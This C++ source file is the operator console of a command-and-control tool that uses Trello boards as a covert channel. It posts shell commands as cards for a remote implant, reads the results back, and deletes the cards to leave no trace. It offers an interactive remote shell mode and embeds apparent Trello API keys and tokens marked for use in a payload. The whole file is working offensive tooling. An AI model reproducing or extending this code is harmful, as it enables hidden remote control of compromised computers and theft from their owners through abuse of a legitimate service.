// attacker.cpp (interactive version)
// Compile: cl /EHsc attacker.cpp /link winhttp.lib

#include "http_utils.h"
#include <iostream>
#include <thread>
#include <chrono>
#include <algorithm>
#include <sstream>
#include <iomanip>
#include <cctype>

// --- Configuration (embed these in your payload) ---

// API_KEY: this identifies your Trello application
const std::string API_KEY  = "a2375382ce03d69998c5f008cea2d7fa";
// TOKEN: this is your Trello user token, which allows access to your boards and lists
const std::string TOKEN    = "ATTA2fca34e54d2c1c8c415d35b806fd182c0ac1f2b5f92e555c4f0c53b3df5c75e4B1BBAEDA";
// BOARD_ID: this is the ID of the board where you want to manage cards
const std::string BOARD_ID = "sIW51uJ8";
// COMMANDS_LIST_ID: this is the ID of the list where you will post commands
const std::string COMMANDS_LIST_ID = "6a6ca4a36f0fdda9c3e26595";
// RESULTS_LIST_ID: this is the ID of the list where you will fetch results
const std::string RESULTS_LIST_ID  = "6a6cb0d238443b157e6481cc";


// Simple URL encoding for special characters
std::string url_encode(const std::string& value) {
    std::ostringstream escaped;
    escaped.fill('0');
    escaped << std::hex;
    for (char c : value) {
        if (isalnum((unsigned char)c) || c == '-' || c == '_' || c == '.' || c == '~') {
            escaped << c;
        } else if (c == ' ') {
            escaped << '+';
        } else {
            escaped << '%' << std::uppercase << std::setw(2) << int((unsigned char)c);
        }
    }
    return escaped.str();
}

// JSON unescaping (same as before)
std::string UnescapeJson(const std::string& s) {
    std::string out;
    out.reserve(s.size());
    for (size_t i = 0; i < s.size(); ++i) {
        if (s[i] == '\\' && i + 1 < s.size()) {
            switch (s[i + 1]) {
                case 'n':  out += '\n'; ++i; break;
                case 'r':  out += '\r'; ++i; break;
                case 't':  out += '\t'; ++i; break;
                case '\\': out += '\\'; ++i; break;
                case '"':  out += '\"'; ++i; break;
                default:   out += s[i];
            }
        } else {
            out += s[i];
        }
    }
    return out;
}

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint;
    if (full.find('?') != std::string::npos)
        full += "&key=" + API_KEY + "&token=" + TOKEN;
    else
        full += "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

// Post a command card (now uses proper URL encoding)
void PostCommand(const std::string& command) {
    std::string fullQuery = "?key=" + API_KEY + "&token=" + TOKEN +
                            "&idList=" + COMMANDS_LIST_ID +
                            "&name=" + url_encode(command);
    std::wstring wPath = std::wstring(L"/1/cards") + std::wstring(fullQuery.begin(), fullQuery.end());
    HttpPost(L"api.trello.com", wPath.c_str(), "");
    std::cout << "[+] Command posted.\n";
}

// [NEW] Fetch and delete a single result card (the oldest open one)
// Returns true if a result was found, and fills 'command' and 'output'.
bool FetchSingleResult(std::string& command, std::string& output) {
    std::string listPath = "/1/lists/" + RESULTS_LIST_ID + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) return false;

    std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");
    std::vector<std::string> cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    if (cardIds.empty()) return false;

    // Use the first (oldest) card
    command = UnescapeJson(cardNames[0]);
    output  = UnescapeJson(cardDescs[0]);

    // Delete it immediately
    std::string deletePath = "/1/cards/" + cardIds[0];
    std::wstring wDeletePath = BuildPath(deletePath);
    HttpDelete(L"api.trello.com", wDeletePath.c_str());

    return true;
}

// Original FetchResults can be kept for the manual 'results' command
void FetchAllResults() {
    std::string listPath = "/1/lists/" + RESULTS_LIST_ID + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) {
        std::cout << "No results or network error.\n";
        return;
    }
    std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");
    std::vector<std::string> cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    for (size_t i = 0; i < cardIds.size(); ++i) {
        // Unescape the JSON‑escaped strings
        std::string command = UnescapeJson(cardNames[i]);
        std::string output  = UnescapeJson(cardDescs[i]);

        std::cout << "\n===== Result =====\n";
        std::cout << "Command: " << command << "\n";
        std::cout << output << "\n";   // now prints real newlines

        // Delete the result card after reading
        std::string deletePath = "/1/cards/" + cardIds[i];
        std::wstring wDeletePath = BuildPath(deletePath);
        HttpDelete(L"api.trello.com", wDeletePath.c_str());
    }
    if (cardIds.empty()) {
        std::cout << "No new results.\n";
    }
}

int main() {
    std::cout << "Trello C2 Attacker Console (Interactive mode enabled)\n";
    std::cout << "Commands:\n"
              << "  cmd <command>    - one-shot (outside session)\n"
              << "  interact         - start an interactive terminal session\n"
              << "  results          - fetch all results (for one-shot)\n"
              << "  quit             - exit\n\n";

    std::string input;
    while (true) {
        std::cout << ">> ";
        std::getline(std::cin, input);
        if (input == "quit") break;

        if (input.rfind("cmd ", 0) == 0) {
            std::string command = input.substr(4);
            PostCommand(command);
        }
        else if (input == "results") {
            FetchAllResults();
        }
        else if (input == "interact") {
            std::cout << "[*] Starting interactive session...\n";
            PostCommand("!session_start");
            std::this_thread::sleep_for(std::chrono::seconds(10));

            // Delete any pending results (including the session start feedback)
            FetchAllResults();

            std::string userCmd;
            std::cout << "[*] Interactive shell. Type 'exit' to quit.\n";
            while (true) {
                std::cout << "shell> ";
                std::getline(std::cin, userCmd);
                if (userCmd == "exit") break;

                PostCommand(userCmd);

                std::string cmd, out;
                bool gotResult = false;
                for (int attempt = 0; attempt < 30 && !gotResult; ++attempt) {
                    if (FetchSingleResult(cmd, out)) {
                        std::cout << out;
                        if (!out.empty() && out.back() != '\n') std::cout << std::endl;
                        gotResult = true;
                    } else {
                        std::this_thread::sleep_for(std::chrono::seconds(1));
                    }
                }
                if (!gotResult)
                    std::cout << "[!] No response within 30 seconds.\n";
            }

            std::cout << "[*] Stopping session...\n";
            PostCommand("!session_stop");
            std::this_thread::sleep_for(std::chrono::seconds(3));
            FetchAllResults();   // optional clean‑up
        }
        else {
            std::cout << "Unknown command.\n";
        }
    }
    return 0;
}